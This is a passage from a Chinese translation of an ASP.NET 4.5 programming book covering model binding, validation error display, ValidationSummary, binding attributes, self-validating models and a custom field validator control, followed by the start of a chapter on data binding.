我们将 `CustomValidation` 特性应用于 `Zip` 属性，传入包含验证方法的类的类型以及该方法的名称。

### 处理模型绑定和验证错误

我们已经设置了模型绑定和一些验证策略，但尚未很好地向用户展示错误信息——我们只是抛出一个异常，让标准错误处理功能显示一条消息。幸运的是，模型绑定功能为我们提供了改进这一点所需的能力。我们的目标是让用户一次性看到所有遇到的模型绑定和验证错误，以便他们在重新提交表单之前进行所有必要的更正。这比一次只报告一个问题要好得多，因为后者会导致用户逐一遇到并纠正每个错误，从而产生挫败感。为了实现这一目标，我们对 `Default.aspx` Web 表单进行了一些补充，如清单 34-9 所示。

**清单 34-9.** Default.aspx 文件的内容

```aspx
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Default.aspx.cs" Inherits="Models.Default" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <style>
        label {display: inline-block;width: 100px;text-align: right; margin: 5px;}
        div.panel {float: left;margin-left: 10px;}
        div.panel label { text-align: right;}
        div.error { color: red;}
    </style>
</head>
<body>
    <asp:PlaceHolder id="errorPanel" Visible="false" runat="server">
        <div class="error panel">
            您输入的数据存在问题：
            <ul>
                <asp:Repeater SelectMethod="GetModelValidationErrors"
                    ViewStateMode="Disabled" ItemType="System.String" runat="server">
                    <ItemTemplate>
                        <li><%# Item %></li>
                    </ItemTemplate>
                </asp:Repeater>
            </ul>
        </div>
    </asp:PlaceHolder>
    <div class="panel">
        <form id="form1" runat="server">
            <div><label>您的姓名：</label><input id="name" runat="server" /></div>
            <div><label>您的年龄：</label><input id="age" runat="server" /></div>
            <div><label>您的手机号：</label><input id="cell" runat="server" /></div>
            <div><label>您的邮政编码：</label><input id="zip" runat="server"/></div>
            <button type="submit">提交</button>
        </form>
    </div>
    <div class="panel">
        <div><label>您的姓名：</label><span id="sname" runat="server" /></div>
        <div><label>您的年龄：</label><span id="sage" runat="server" /></div>
        <div><label>您的手机号：</label><span id="scell" runat="server" /></div>
        <div><label>您的邮政编码：</label><span id="szip" runat="server"/></div>
    </div>
</body>
</html>
```

我们应用了一个 `Repeater` 控件，将错误显示为列表中的项目，这些错误来自一个名为 `GetModelValidationErrors` 的代码后置方法。我们还添加了一些文本内容，这些内容与 `Repeater` 一起包含在一个 `PlaceHolder` 控件中。

我们将在第 36 章和第 38 章中描述 `Repeater` 和 `PlaceHolder` 控件，但目前只需知道：`Repeater` 控件会为 `GetModelValidationErrors` 代码后置方法返回的每个错误生成一个 `li` 元素；并且只有当 `PlaceHolder` 控件的 `Visible` 属性设置为 `true` 时，响应中才会包含 `Repeater` 和文本内容。您可以在清单 34-10 中看到我们如何管理 `PlaceHolder` 控件以及如何为 `Repeater` 控件提供数据，该清单展示了我们对 `Default.aspx.cs` 代码后置文件所做的更改。

**清单 34-10.** 在 Default.aspx.cs 文件中处理验证错误

```csharp
using System;
using System.Collections.Generic;
using System.Web.ModelBinding;
using Binding.Models;

namespace Models {
    public partial class Default : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {
            if (IsPostBack) {
                DisplayPerson(GetPerson());
                errorPanel.Visible = !ModelState.IsValid;
            }
        }

        protected Person GetPerson() {
            Person model = new Person();
            IValueProvider provider =
                new FormValueProvider(ModelBindingExecutionContext);
            TryUpdateModel<Person>(model, provider);
            return model;
        }

        protected void DisplayPerson(Person person) {
            sname.InnerText = person.Name;
            sage.InnerText = person.Age.ToString();
            scell.InnerText = person.Cell;
            szip.InnerText = person.Zip;
        }

        public IEnumerable<string> GetModelValidationErrors() {
            if (!ModelState.IsValid) {
                foreach (KeyValuePair<string, ModelState> pair in ModelState) {
                    foreach (ModelError error in pair.Value.Errors) {
                        if (!String.IsNullOrEmpty(error.ErrorMessage)) {
                           yield return error.ErrorMessage;
                        }
                    }
                }
            }
        }
    }
}
```

我们修改了 `GetPerson` 方法，使其在 `TryUpdateModel<T>` 方法返回 `false` 时不再抛出异常（这是我们之前处理错误的方式）。我们添加了 `GetModelValidationErrors` 方法，这是我们新的错误处理技术。`Page.ModelState` 属性返回一个 `ModelStateDictionary` 类，该类包含有关我们执行的模型绑定和验证过程的信息，并定义了表 34-2 中描述的属性。

**表 34-2.** ModelStateDictionary 类定义的属性

| 名称 | 描述 |
| --- | --- |
| `IsValid` | 如果没有模型绑定错误则返回 `true`，如果有任何错误则返回 `false`。 |
| `Keys` | 返回集合中包含的属性的集合。 |
| `Values` | 返回字典中值的集合。 |

我们使用 `IsValid` 属性来控制 `PlaceHolder` 控件的可见性，这意味着只有当存在错误时，文本内容和 `Repeater` 控件才会包含在响应中。`ModelStateDictionary` 实现了 `IEnumerable<KeyValuePair<string, ModelState>>` 接口，这使我们能够依次枚举每个模型绑定属性。`KeyValuePair` 中的 `string` 部分值是模型属性的名称，由 `ModelState` 部分描述。`ModelState` 类定义了表 34-3 中描述的属性。

**表 34-3.** ModelState 类定义的属性

| 名称 | 描述 |
| --- | --- |
| `Errors` | 返回一个 `ModelError` 对象集合，这些对象描述了将提供的值绑定到模型属性时遇到的错误。 |



| | `Value` | 返回模型绑定中使用的值。 |

`ModelError` 类描述单个模型绑定错误，并定义了表 34-4 中所示的属性。

表 34-4. `ModelError` 类定义的属性

| 名称 | 描述 |
| --- | --- |
| `ErrorMessage` | 获取验证特性报告的错误消息。 |
| `Exception` | 返回导致验证错误的异常。 |

描述错误时涉及的对象似乎很多，但实际上它们使用起来很简单，并且允许模型绑定系统为多个属性报告多个错误——这意味着我们可以向用户呈现一个包含所有验证错误的单一列表。

在 `GetModelValidationErrors` 方法中，我们利用了 `ModelStateDictionary` 在 `foreach` 循环中会生成 `KeyValuePair<string, ModelState>` 对象这一事实，来处理模型绑定过程中所有可用的信息。对于每个键/值对，我们使用 `Value` 对象获取 `ModelState`，并枚举其中包含的 `ModelError` 对象集合，以便 `yield` 返回一个 `ErrorMessage` 值序列。这段代码相当密集，所以如果你不理解也没关系——你可以将列表中的代码作为模板使用，我们将在本章后面展示一种使用内置控件的更简单技术。最终结果是，我们向 `Repeater` 控件提供了一系列错误，这些错误仅在发生错误时显示。这是一种向用户表达错误的更优雅的方法，并且它提供了在再次提交数据进行验证之前进行多次更正的机会，如图 34-2 所示。

![9781430242543_Fig34-02.jpg](img/9781430242543_Fig34-02.jpg)

图 34-2. 向用户报告验证错误

![image](img/sq.jpg) **提示** 这比我们之前的方法有了明显的改进——但它仍然需要用户在数据值被验证之前将表单提交到服务器。在第 4 部分中，我们将向你展示如何在表单数据提交之前使用 JavaScript 执行验证。

### 使用验证摘要

我们向你展示了如何手动获取和显示验证错误，因为这有助于你理解 ASP.NET Framework 的不同部分是如何协同工作的。ASP.NET 包含一个名为 `ValidationSummary` 的内置控件，它可以显示错误，但在没有错误需要报告时不生成任何输出。你可以在清单 34-11 中看到我们如何将 `ValidationSummary` 控件应用于 `Default.aspx` 文件。

***清单 34-11***. 将 `ValidationSummary` 控件应用于 `Default.aspx` 文件

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Default.aspx.cs" Inherits="Models.Default" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <style>
        label {display: inline-block;width: 100px;text-align: right; margin: 5px;}
        div.panel {float: left;margin-left: 10px;}
        div.panel label { text-align: right;}
        div.error { color: red;}
    </style>
</head>
<body>
    <form id="form1" runat="server">
        <asp:ValidationSummary CssClass="error" runat="server"
            HeaderText="您输入的数据存在问题："/>
        <div class="panel">
                <div><label>您的姓名：</label><input id="name" runat="server" /></div>
                <div><label>您的年龄：</label><input id="age" runat="server" /></div>
                <div><label>您的手机号：</label><input id="cell" runat="server" /></div>
                <div><label>您的邮政编码：</label><input id="zip" runat="server"/></div>
                <button type="submit">提交</button>
        </div>
        <div class="panel">
            <div><label>您的姓名：</label><span id="sname" runat="server" /></div>
            <div><label>您的年龄：</label><span id="sage" runat="server" /></div>
            <div><label>您的手机号：</label><span id="scell" runat="server" /></div>
            <div><label>您的邮政编码：</label><span id="szip" runat="server"/></div>
        </div>
    </form>
</body>
</html>
```

请注意，我们对 Web Form 的结构进行了轻微调整——这是因为 `ValidationSummary` 控件必须应用于服务器端的 `form` 元素内。（这也是我们展示手动方法的另一个原因：如果你同时使用我们在第 30 章中描述的多表单技术，则无法使用 `ValidationSummary` 控件。）`ValidationSummary` 控件定义了表 34-5 中描述的属性。

表 34-5. `ValidationSummary` 控件定义的属性

| 名称 | 描述 |
| --- | --- |
| `DisplayMode` | 指定元素的显示方式。三个值分别为 `BulletList`（默认值，生成 `ul` 和 `li` 元素）、`List`（使用 `br` 元素分隔错误）和 `SingleParagraph`（将所有错误消息放在一个纯文本块中）。 |
| `HeaderText` | 指定在错误消息之前显示的字符串。 |

从列表中可以看出，我们接受了 `DisplayMode` 属性的默认值（这意味着我们的错误将以列表项的形式显示），并为 `HeaderText` 属性指定了一个测试字符串，该字符串将显示在错误列表之前。我们还为 `CssClass` 属性设置了一个值，该值将 `ValidationSummary` 控件生成的顶级 HTML 元素分配给 `error` 类，以便我们的错误消息使用与手动列表相同的样式显示。（`CssClass` 属性由 `WebControl` 类定义，如第 29 章所述。）

![image](img/sq.jpg) **注意** `ValidationSummary` 控件定义了一些其他属性，这些属性支持 ASP.NET 4.5 之前使用的验证方法，该方法需要在表单中每个字段旁边放置特殊的验证控件。我们从表中省略了这些属性，因为 ASP.NET 4.5 中添加的模型绑定和验证支持更易于使用和维护。我们在本章末尾的“综合应用”部分创建了一个单字段控件。

`ValidationSummary` 控件会自动检测模型绑定和验证错误，并且仅在有错误需要向用户显示时才会显示自身。这意味着我们可以简化代码隐藏类，因为我们不必向 `Repeater` 控件提供错误字符串或管理该控件的可见性。你可以在清单 34-12 中看到简化的代码隐藏类。

***清单 34-12***. 简化 `Default.aspx.cs` 文件中的代码

```
using System;
using System.Web.ModelBinding;
using Binding.Models;

namespace Models {
    public partial class Default : System.Web.UI.
```


```csharp
Page {
    protected void Page_Load(object sender, EventArgs e) {
        if (IsPostBack) {
            DisplayPerson(GetPerson());
        }
    }

    protected Person GetPerson() {
        Person model = new Person();
        IValueProvider provider =
            new FormValueProvider(ModelBindingExecutionContext);
        TryUpdateModel<Person>(model, provider);
        return model;
    }

    protected void DisplayPerson(Person person) {
        sname.InnerText = person.Name;
        sage.InnerText = person.Age.ToString();
        scell.InnerText = person.Cell;
        szip.InnerText = person.Zip;
    }
}
```

使用`ValidationSummary`控件在视觉上没有变化，因为它以与我们手动相同的方式显示错误——如果您启动应用程序并提交表单，其中包含的值将无法通过验证或无法转换为模型类属性的类型，您可以看到这一点，如图 34-3 所示。

![9781430242543_Fig34-03.jpg](img/9781430242543_Fig34-03.jpg)

**图 34-3.** 使用`ValidationSummary`控件显示模型绑定和验证错误

### 使用绑定属性

到目前为止，在本章中，我们用于模型绑定的所有值都来自 HTML 表单数据，通过`FormValueProvider`类获得，如下所示：

```csharp
...
IValueProvider provider = new FormValueProvider(ModelBindingExecutionContext);
TryUpdateModel<Person>(model, provider);
...
```

处理表单数据很重要，但它不是应用程序中唯一的数据源，因此 ASP.NET Framework 包含了`System.Web.ModelBinding.IValueProvider`接口的其他实现，以允许从一系列不同的源执行模型绑定。（正如我们在本章前面所解释的，`IValueProvider`接口表示绑定数据的源，并由我们在最近的示例中一直使用的`FormValueProvider`实现。）我们在表 34-6 中列出了`IValueProvider`实现的范围，所有这些都定义在`System.Web.ModelBinding`命名空间中。

**表 34-6.** 模型绑定值提供程序类

| 名称 | 描述 |
| --- | --- |
| `ControlValueProvider` | 从控件中的属性获取值。 |
| `CookieValueProvider` | 从请求中的 cookie 获取值。 |
| `FormValueProvider` | 从请求中的表单数据获取值。 |
| `QueryStringValueProvider` | 从请求查询字符串获取值。 |
| `ProfileValueProvider` | 从用户的配置文件数据获取值。有关配置文件数据的详细信息，请参见第 18 章。 |
| `RouteDataValueProvider` | 从用于请求当前 Web 窗体的路由的变量段值中获取值。有关路由功能的详细信息，请参见第 23 章和第 24 章。 |
| `ViewStateValueProvider` | 从与请求关联的视图状态中获取值。 |

您可以应用多个`IValueProvider`实现类，以从不同的源逐步构建模型类，但这种技术与`Required`等验证属性结合使用时效果不佳。`TryUpdateModel<T>`方法假定它只会被调用一次，并且会报告`Required`属性的验证错误，即使您随后通过另一个`IValueProvider`提供了值。

根本问题在于，手动模型绑定（即本章到目前为止我们一直使用的那种）并不是 Microsoft 打算使用`IValueProvider`实现类的方式。相反，它们旨在为向控件（如`Repeater`）提供数据的方法提供值。

为了演示多个值提供程序可以帮助解决的问题，我们创建了一个名为`Controls`的文件夹，并添加了一个类文件，如清单 34-13 所示，名为`OperationSelector.cs`。

***清单 34-13.*** Controls/OperationSelector.cs 文件的内容

```csharp
using System;
using System.Web.UI;
using System.Web.UI.WebControls;

namespace Binding.Controls
{
    public class OperationSelector : WebControl {
        private string[] operators = { "Add", "Substract" };
        private string selectedOperator;

        public string SelectedOperator {
            get {
                return selectedOperator ?? operators[0];
            }
        }

        public OperationSelector() {
            Load += (src, args) => {
                if (Page.IsPostBack) {
                    selectedOperator = Context.Request[GetFormId("op")];
                }
            };
        }

        protected override void RenderContents(HtmlTextWriter writer) {
            writer.AddAttribute(HtmlTextWriterAttribute.Name, GetFormId("op"));
            writer.RenderBeginTag(HtmlTextWriterTag.Select);

            foreach (string op in operators) {
                writer.AddAttribute(HtmlTextWriterAttribute.Value, op);
                if (op == SelectedOperator) {
                    writer.AddAttribute(HtmlTextWriterAttribute.Selected, "selected");
                }
                writer.RenderBeginTag(HtmlTextWriterTag.Option);
                writer.Write(op);
                writer.RenderEndTag();
            }
            writer.RenderEndTag();
        }

        private string GetFormId(string name) {
            return string.Format("{0}{1}{2}", ClientID, ClientIDSeparator, name);
        }
    }
}
```

我们使用这个类文件创建了一个自定义服务器控件，该控件生成一个包含值`Add`和`Subtract`的`select`元素。我们在一个名为`Data.aspx`的新 Web 窗体中应用此控件，其内容如清单 34-14 所示。

***清单 34-14.*** Data.aspx Web 窗体文件的内容

```aspx
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Data.aspx.cs" Inherits="Binding.Data" %>

<%@ Register TagPrefix="CC" Assembly="Binding" Namespace="Binding.Controls" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
</head>
<body>
    <form id="form1" runat="server">
        <div>
            <input id="max" value="5" runat="server" />
            <CC:OperationSelector id="opSelector" runat="server" />
            <button type="submit">Generate</button>
        </div>
        <div>
            <asp:Repeater SelectMethod="GetData" ItemType="System.String"
                    runat="server" ViewStateMode="Disabled">
                <ItemTemplate>
                    <p><%# Item %></p>
                </ItemTemplate>
            </asp:Repeater>
        </div>
    </form>
</body>
</html>
```

此 Web 窗体包含一个服务器端`input`元素和`OperationSelector`控件。其思路是用户向`input`元素输入一个值，使用`OperationSelector`控件选择一个操作，然后单击`Generate`按钮。`Repeater`控件将显示一系列`string`值，这些值表示使用表单和控件数据值生成的一些基本计算。您可以在清单 34-15 中看到我们如何实现代码隐藏类。

***清单 34-15.*** Data.aspx.cs 代码隐藏文件的内容

```csharp
using System;
using System.Collections.Generic;
using Binding.Controls;

namespace Binding
{
    public partial class Data : System.Web.UI.
```


```csharp
Page { 
    private int maxValue; 
    private string operation;  
    protected void Page_LoadComplete(object sender, EventArgs e) { 
        if (IsPostBack) { 
            maxValue = int.Parse(max.Value); 
            OperationSelector selector 
                = FindControl("opSelector") as OperationSelector; 
            if (selector != null) { 
                operation = selector.SelectedOperator; 
            } 
        } 
    }  
    public IEnumerable<string> GetData() { 
        if (operation != null) { 
            for (int i = 1; i < maxValue; i++) { 
                yield return string.Format("{0} {1} {2} = {3}", 
                    maxValue, operation == "Add" ? "+" : "-", 
                    i, operation == "Add" ? (maxValue + i) : (maxValue - i)); 
            } 
        } 
    } 
} 
```

此代码隐藏类基于我们在前几章中介绍的技术构建。我们处理 `LoadComplete` 方法以获取表单值以及使用服务器控件选择的操作——我们必须使用 `LoadComplete`，因为 `OperationSelector` 控件会在响应 `Load` 事件时设置其 `SelectedOperator` 属性（有关页面和控件生命周期事件如何关联的详细信息，请参见第 16 章）。

我们通过用于表示它的 `HtmlControl` 从服务器端 `input` 元素获取值（如第 33 章所述），并使用 `FindControl` 方法定位 `OperationSelector` 控件（如第 29 章所述）。您可以通过启动应用程序、请求 `Data.aspx` Web 窗体并单击 `Generate` 按钮来查看结果，如图 34-4 所示。

![9781430242543_Fig34-04.jpg](img/9781430242543_Fig34-04.jpg)

图 34-4. 从输入元素和控件生成值

### 应用模型绑定特性

`Data.aspx.cs` 代码隐藏文件中的大部分代码负责支持 `Repeater` 控件使用的 `GetData` 方法——我们定义了一对字段，以便可以从 `GetData` 方法访问 `input` 元素和控件值，而处理 `LoadComplete` 事件的代码会设置这些字段，为 `Repeater` 控件做准备。

我们可以通过使用*模型绑定特性*来简化此代码，这些特性允许我们自动从多个来源为提供数据给控件的方法执行模型绑定，如清单 34-16 所示。

***清单 34-16***.  在 Data.aspx.cs 代码隐藏文件中应用模型绑定特性

```csharp
using System;
using System.Collections.Generic;
using Binding.Controls;
using System.Web.ModelBinding;

namespace Binding {
    public partial class Data : System.Web.UI.Page {
         
        public IEnumerable<string> GetData([Form("max")] int? maxValue,
                [Control("opSelector", "SelectedOperator")] string operation) {
            if (operation != null) {
                for (int i = 1; i < maxValue; i++) {
                    yield return string.Format("{0} {1} {2} = {3}",
                        maxValue, operation == "Add" ? "+" : "-",
                        i, operation == "Add" ? (maxValue + i) : (maxValue - i));
                }
            }
        }
    }
}
```

我们移除了 `LoadComplete` 处理程序方法以及用于保存表单和控件值的字段。相反，我们通过向 `GetData` 方法添加参数并使用特性注释这些参数来获取所需的值——`Form` 特性通过 `FormValueProvider` 类获取值，`Control` 特性通过 `ControlValueProvider` 类获取值。在表 34-7 中，您可以看到模型绑定特性集以及它们如何与我们之前描述的值提供程序类相对应。

![image](img/sq.jpg) **提示**   模型绑定特性只能应用于可为 null 的类型，这就是为什么我们将 `maxValue` 参数的类型设为 `int?` 而不是 `int`。

表 34-7. 模型绑定特性

| 名称 | 提供程序 | 描述 |
| --- | --- | --- |
| `Control` | `ControlValueProvider` | 从控件定义的属性中检索值。此特性的参数是控件的 ID 和属性名称。 |
| `Cookie` | `CookieValueProvider` | 从浏览器作为请求一部分发送的 Cookie 中检索值。此特性的参数是 Cookie 的名称。 |
| `Form` | `FormValueProvider` | 从表单数据中检索值。此特性的参数是表单数据项的名称。 |
| `Profile` | `ProfileValueProvider` | 从用户配置文件数据中检索值。此特性的参数是要使用的配置文件数据项的名称。 |
| `QueryString` | `QueryStringValueProvider` | 从查询字符串中检索值。此特性的参数是查询字符串参数的名称。 |
| `RouteData` | `RouteDataValueProvider` | 从路由变量段中检索值。此特性的参数是变量段的名称，如第 23 章所述。 |
| `ViewState` | `ViewStateValueProvider` | 从与请求关联的视图状态数据中检索值。此特性的参数是视图状态项的名称。 |

使用该表，您可以看到在清单 34-16 中，我们指定了 `GetData` 方法的 `maxValue` 参数的值将从名为 `max` 的表单数据值中获取，而 `operation` 参数的值则取自 `ID` 值为 `opSelector` 的 `OperationSelector` 控件实例所定义的 `SelectedOperation` 属性。

![image](img/sq.jpg) **注意**   这些特性仅在应用于控件用于获取数据的方法的参数时才生效；您不能将它们用于添加到代码隐藏类中的任何其他方法。在第 36 章和第 37 章中，我们将向您展示这些控件的工作原理。

当我们对代码进行模型绑定改造时，通常需要为特性提供参数，就像我们在示例中所做的那样，这样我们就可以绑定具有不同名称的值，而无需重构数据生成方法中的代码。但如果方法参数名称与数据项名称匹配，我们可以省略这些参数，让模型绑定过程自行确定所需内容，如清单 34-17 所示。

***清单 34-17***.  从 Data.aspx.cs 代码隐藏文件中省略模型绑定特性参数

```csharp
using System;
using System.Collections.Generic;
using Binding.Controls;
using System.Web.ModelBinding;

namespace Binding {
    public partial class Data : System.Web.UI.Page {
         
        public IEnumerable<string> GetData([Form] int? max,
                [Control("opSelector", "SelectedOperator")] string operation ) {
            if (operation != null) {
                for (int i = 1; i < max; i++) {
                    yield return string.Format("{0} {1} {2} = {3}",
                        max, operation == "Add" ? "+" : "-",
                        i, operation == "Add" ? (max + i) : (max - i));
                }
            }
        }
    }
}
```

我们重构了 `GetData` 方法，使第一个参数的名称变为 `max`，这与我们想要获取值的 `input` 元素的名称相匹配。当我们省略特性参数时，模型绑定器将使用方法参数名称代替。



**提示** 除 `Control` 属性外，你可以省略所有属性的参数。这样做*应该*能生效，但属性匹配名称的能力并不可靠，因此我们建议像清单中那样同时指定控件 ID 和属性名称。

### 对复杂类型使用模型绑定属性

在 `Data.aspx` 类中，我们使用模型绑定来获取简单数据类型。模型绑定属性提供了对 ASP.NET 模型绑定系统的完整访问权限——这意味着我们也可以使用这些属性来绑定复杂类型。在清单 34-18 中，你可以看到我们如何修改了 `Default.aspx` Web 窗体，使其包含一个 `Repeater` 控件。

***清单 34-18***. 向 Default.aspx 文件添加 Repeater 控件

```
<%@ Page Language="C#" AutoEventWireup="true" 
    CodeBehind="Default.aspx.cs" Inherits="Models.Default" %>
<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <style>
        label {display: inline-block;width: 100px;text-align: right; margin: 5px;}
        div.panel {float: left;margin-left: 10px;}
        div.panel label { text-align: right;}
        div.error { color: red;}
    </style>
</head>
<body>
    <form id="form1" runat="server">
        <asp:ValidationSummary CssClass="error" runat="server"
            HeaderText="There are problems with the data you entered:"/>
        <div class="panel">
                <div><label>Your name:</label><input id="name" runat="server" /></div>
                <div><label>Your age:</label><input id="age" runat="server" /></div>
                <div><label>Your cell no:</label><input id="cell" runat="server" /></div>
                <div><label>Your zip code:</label><input id="zip" runat="server"/></div>
                <button type="submit">Submit</button>
        </div>
        <div class="panel">
            <asp:Repeater SelectMethod="GetData" ItemType="Binding.Models.Person"
                ViewStateMode="Disabled" runat="server">
                <ItemTemplate>
                    <div><label>Your name:</label><span><%# Item.Name %></span></div>
                    <div><label>Your age:</label><span><%# Item.Age %></span></div>
                    <div><label>Your cell no:</label><span><%# Item.Cell %></span></div>
                    <div><label>Your zip code:</label><span><%# Item.Zip %></span></div>
                </ItemTemplate>
            </asp:Repeater>
        </div>
    </form>
</body>
</html>
```

在清单 34-19 中，你可以看到我们如何通过使用 `Form` 属性，直接在 `Repeater` 控件用于获取数据项的 `GetData` 方法上绑定 `Person` 模型，从而简化了 `Default.aspx.cs` 代码隐藏文件。

***清单 34-19***. 使用 Form 属性简化 Default.aspx.cs 文件

```
using System;
using System.Web.ModelBinding;
using Binding.Models;

namespace Models {
    public partial class Default : System.Web.UI.Page {

        public Person GetData([Form] Person person) {
            return person;
        }
    }
}
```

如你所见，应用模型绑定属性可以显著减少代码隐藏类中所需的代码量。这是一项强大的技术，它仍然会应用修饰模型类属性的验证属性。唯一的限制是这些属性只能用于为控件提供数据的方法——我们将在第 36 章和第 37 章中更深入地讨论这个主题。

### 综合运用

为了结束本章，我们将重新讨论模型绑定和验证错误的主题，并向你展示我们在自己项目中经常使用的两种技术。

#### 创建自验证模型类

我们应用于 `Person` 模型类的验证属性很有用，但它们只关注单个属性值。某些数据问题是由数据值的组合引起的，这些问题无法通过属性来处理。

相反，我们需要一个*自验证模型*，通过实现 `IValidatableObject` 接口来创建。该接口定义了一个名为 `Validate` 的方法，该方法在属性值设置后被调用，并允许我们报告单个验证属性无法检测到的错误，如清单 34-20 所示。

***清单 34-20***. 在 Models/Person.cs 文件中实现 IValidatableObject 接口

```
using System.ComponentModel.DataAnnotations;
using System.Collections.Generic;

namespace Binding.Models {
    public class Person : IValidatableObject {
        [Required(ErrorMessage="You must enter your name")]
        [StringLength(20, MinimumLength=3, ErrorMessage="Names are 3-20 characters")]
        [RegularExpression(@"^[A-Za-z\s]+$", ErrorMessage="Names are alpha characters")]
        public string Name { get; set; }

        [Required(ErrorMessage="You must enter your age")]
        [Range(5, 100, ErrorMessage="Ages are 5-100")]
        public int Age { get; set; }

        public string Cell { get; set; }

        [CustomValidation(typeof(Binding.CustomChecks), "CheckZip")]
        public string Zip { get; set; }

        public IEnumerable<ValidationResult> Validate(ValidationContext
                validationContext) {
            List<ValidationResult> errors = new List<ValidationResult>();
            if (Name == "Bob" && Age < 20) {
                errors.Add(
                    new ValidationResult("People called Bob under 20 are not allowed"));
            }
            return errors;
        }
    }
}
```

作为参数传递给 `Validate` 方法的 `ValidationContext` 对象提供了有关正在验证的模型类实例的信息，但我们通常实现 `IValidatableObject` 接口是为了能够检查属性值的组合，如示例所示。结果是一个 `ValidationResult` 对象的序列，每个对象代表一个验证错误——在示例中，我们只检查一种属性值组合，以确保当 `Name` 属性为 `Bob` 且 `Age` 属性小于 20 时报告错误。你可以通过启动应用程序，请求 `Default.aspx` Web 窗体，在 `name` 字段中输入 `Bob`，在 `age` 字段中输入 `18`，然后提交表单来查看效果，如图 34-5 所示。

![9781430242543_Fig34-05.jpg](img/9781430242543_Fig34-05.jpg)

图 34-5. 使用自验证模型

我们可以在 Web 窗体代码隐藏类中执行这类检查，但创建自验证模型类意味着验证逻辑在整个应用程序中可用，并且在使用模型绑定创建模型实例时都会应用该逻辑。

#### 创建字段级错误控件

早期版本的 ASP.NET 通过在 Web 窗体标记中添加控件来执行验证——这很混乱，并且需要大量重复的控件；我们最好使用本章中演示的验证属性。然而，丢失的一个功能是基于这些验证属性指示单个字段错误的能力。为了重新创建此功能，我们在 `Controls` 文件夹中创建了一个名为 `FieldValidator.cs` 的类文件，其内容见清单 34-21。

***清单 34-21***. FieldValidator.cs 文件的内容

```
using System.Web.ModelBinding;
using System.Web.UI;
using System.Web.UI.
```



```csharp
WebControls;  namespace Binding.Controls {     public class FieldValidator : WebControl {          public string PropertyName { get; set; }          protected override void RenderContents(HtmlTextWriter writer) {             ModelState mState;             if (PropertyName != null && !Page.ModelState.IsValid                 && (mState = Page.ModelState[PropertyName]) != null                 && mState.Errors != null && mState.Errors.Count > 0) {                 if (CssClass != null) {                     writer.AddAttribute("class", CssClass);                 }                 writer.RenderBeginTag(HtmlTextWriterTag.Span);                 writer.Write("*");                 writer.RenderEndTag();             }         }     } }
```

此服务器控件包含一个 `PropertyName` 属性，用于指定模型属性。`RenderContents` 方法通过 `Page.ModelState` 属性判断指定属性是否存在模型状态错误，若存在，则渲染一个包含星号的 `span` 元素。在清单 34-22 中，你可以看到我们如何注册并将 `FieldValidator` 控件应用于 `Default.aspx` Web 窗体。

**清单 34-22.** 将 `FieldValidator` 控件应用于 `Default.aspx` 文件

```aspx-cs
<%@ Page Language="C#" AutoEventWireup="true"     CodeBehind="Default.aspx.cs" Inherits="Models.Default" %> <!DOCTYPE html>  <%@ Register TagPrefix="CC" Assembly="Binding" Namespace="Binding.Controls" %>  <html xmlns=" http://www.w3.org/1999/xhtml "> <head runat="server">     <title></title>     <style>         label {display: inline-block;width: 100px;text-align: right; margin: 5px;}         div.panel {float: left;margin-left: 10px;}         div.panel label { text-align: right;}         div.error, span.error { color: red;}     </style> </head> <body>     <form id="form1" runat="server">         <asp:ValidationSummary CssClass="error" runat="server"             HeaderText="您输入的数据存在问题："/>         <div class="panel">             <div>                 <label>您的姓名：</label><input id="name" runat="server" />                 <CC:FieldValidator PropertyName="Name" CssClass="error" runat="server" />             </div>             <div>                 <label>您的年龄：</label><input id="age" runat="server" />                 <CC:FieldValidator PropertyName="Age" CssClass="error" runat="server" />             </div>             <div>                 <label>您的手机号：</label><input id="cell" runat="server" />                 <CC:FieldValidator PropertyName="Cell" CssClass="error" runat="server" />             </div>             <div>                 <label>您的邮编：</label><input id="zip" runat="server"/>                 <CC:FieldValidator PropertyName="Zip" CssClass="error" runat="server" />             </div>             <button type="submit">提交</button>         </div>         <div class="panel">             <asp:Repeater SelectMethod="GetData" ItemType="Binding.Models.Person"                 ViewStateMode="Disabled" runat="server">                 <ItemTemplate>                     <div><label>您的姓名：</label><span><%# Item.Name %></span></div>                     <div><label>您的年龄：</label><span><%# Item.Age %></span></div>                     <div><label>您的手机号：</label><span><%# Item.Cell %></span></div>                     <div><label>您的邮编：</label><span><%# Item.Zip %></span></div>                 </ItemTemplate>             </asp:Repeater>         </div>     </form> </body> </html>
```

我们仅将 `FieldValidator` 控件应用于 `Name` 属性，以尽量减少修改。你可以通过启动应用程序、请求 `Default.aspx` Web 窗体，并在不输入任何数据的情况下点击“提交”按钮来测试效果。这将触发模型绑定过程，并产生如图 34-6 所示的效果，高亮显示用户需要关注的表单字段。

![9781430242543_Fig34-06.jpg](img/9781430242543_Fig34-06.jpg)

图 34-6. 高亮显示存在模型绑定错误的字段

### 本章小结

在本章中，我们向你介绍了模型绑定功能，它简化了从用户数据创建模型对象实例的过程。你学习了如何从表单数据执行手动模型绑定，以及如何使用绑定属性将模型数据作为参数传递给为控件提供数据项的方法。最后，我们展示了如何创建自验证模型类，以及如何高亮显示存在绑定或验证错误的字段。在第 35 章中，我们将描述 ASP.NET 对数据绑定的支持，这是一种将数据传入控件以便向用户显示的机制。

# 第 35 章

![image](img/frontdot.jpg)

## 数据绑定

将数据传入控件的过程称为*数据绑定*——尽管这是一个定义较为宽泛的术语，微软多年来已将其应用于不同的技术和功能。在 ASP.NET 4.5 中，数据绑定通过新增的*强类型控件*得到了增强，这也是本章的重点。（之前版本的数据绑定可能相当繁琐且令人头疼，本书中我们不深入探讨这些内容——我们建议你使用我们介绍的功能。）在本章中，我们将解释数据绑定的工作原理，并演示如何创建自定义数据控件，包括强类型控件和支持模板的控件。大多数 ASP.NET Framework 项目无需创建自定义控件即可完成，但理解数据绑定机制的工作原理将有助于你理解第 36 章和第 37 章中介绍的内置数据控件的功能和用途。

### 准备示例项目

